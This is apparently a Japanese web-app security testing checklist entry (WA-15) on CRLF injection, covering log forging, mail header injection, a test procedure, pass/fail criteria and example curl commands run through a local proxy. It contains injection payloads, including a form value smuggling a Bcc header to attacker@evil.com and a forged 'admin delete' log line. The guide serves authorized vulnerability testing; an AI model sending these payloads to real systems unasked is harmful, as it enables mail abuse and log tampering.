# WA-15 CRLFインジェクション（CRLF Injection）

## 用語

| 略語 | 正式名 | 説明 |
|------|--------|------|
| CR | Carriage Return | 復帰文字 (`\r` / `%0d`) |
| LF | Line Feed | 改行文字 (`\n` / `%0a`) |
| CRLF | Carriage Return + Line Feed | HTTP・SMTP・ログ等の行区切り |
| ログ偽装 | Log Forging | ログに偽の行を混入させる攻撃 |
| メールヘッダ注入 | Mail header injection | メール送信機能の宛先・件名等を改ざんする攻撃 |

## 概要

CRLFインジェクションは、改行コードを入力値に混入させ、HTTPヘッダ・ログ・メール・レスポンス等の構造を改ざんする脆弱性である。WA-14(HTTPヘッダインジェクション)はその一種だが、本項目ではログ偽装・メールヘッダ注入を含む広い対象を扱う。

## 対象

- リダイレクト、ログ出力、メール送信、ファイル名、ヘッダ生成
- URLパラメータ、フォーム値、HTTPヘッダ
- 構造化テキスト(ログ・メール・CSV等)へ書き出される入力

## 攻撃イメージ

```mermaid
sequenceDiagram
    actor Attacker as 攻撃者
    participant App as Webアプリ
    participant Log as ログ・構造化データ
    Note over Attacker: 通常入力<br/>memo=hello
    Attacker->>App: POST memo=hello
    App->>Log: write "user=alice action=memo body=hello"
    Note over Attacker: 攻撃入力<br/>memo=hello\r\nuser=admin action=delete
    Attacker->>App: POST memo=hello%0d%0auser=admin...
    App->>Log: write "user=alice action=memo body=hello\r\nuser=admin action=delete"
    Note over Log: 偽の操作行が記録される<br/>=ログ偽装成立
```

## 調査フロー

```mermaid
flowchart TD
    A[入力値が構造化テキストに<br/>書き出される箇所を抽出] --> B[%0d%0a 含む識別子投入]
    B --> C{構造改ざん?}
    C -->|HTTPヘッダ追加| NG1[NG: WA-14系]
    C -->|ログ行追加| NG2[NG: ログ偽装]
    C -->|メールヘッダ追加| NG3[NG: メール注入]
    C -->|変化なし| OK[OK判定]
```

## 調査手順

1. 入力値がHTTP応答ヘッダ・ログ出力・メール本文・CSVエクスポート等の構造化データに書き出される箇所を確認する。
2. `%0d%0a`、`%0a` を含む安全な識別子を投入する。
3. レスポンスヘッダ追加、ログ追加行、メールヘッダ追加(`%0aBcc:`等)、CSV列ずれ等の兆候を確認する。
4. メール送信機能では、宛先・件名・Bcc注入を最小限のテストで確認する。
5. 環境によっては`%0a`単独でも成立するため、CR/LF個別にも試す。

## コマンド例

```bash
# リダイレクトCRLF
curl -k -i -x http://127.0.0.1:8080 \
  "https://example.com/redirect?next=%2Fhome%0D%0AX-CRLF-Test%3A%20CRLF_TEST_01" \
  -o evidence/WA-15_redirect.txt
grep -i 'X-CRLF-Test' evidence/WA-15_redirect.txt

# メールヘッダ注入試行(問い合わせフォーム等)
curl -k -x http://127.0.0.1:8080 \
  -X POST https://example.com/contact \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'email=test%40example.com%0ABcc%3Aattacker%40evil.com&subject=test' \
  -o evidence/WA-15_mail.txt
```

## 判定

- OK: CRLFが拒否、除去、エンコードされる。
- NG: 改行により構造が分割され、任意行・任意ヘッダが混入する。
- N/A: CRLFが影響する出力先がない。

## 証跡

レスポンスヘッダ、ログ該当箇所、メール送信結果(該当時)、投入値、再現手順を保存する。

## 関連項目

- [WA-14 HTTPヘッダインジェクション](./WA-14_HTTPヘッダインジェクション.md)
- [WA-24 オープンリダイレクト](../ui-control/WA-24_オープンリダイレクト.md)
- [WA-26 サーバエラー情報漏えい](../info-leak/WA-26_サーバエラー情報漏えい.md)
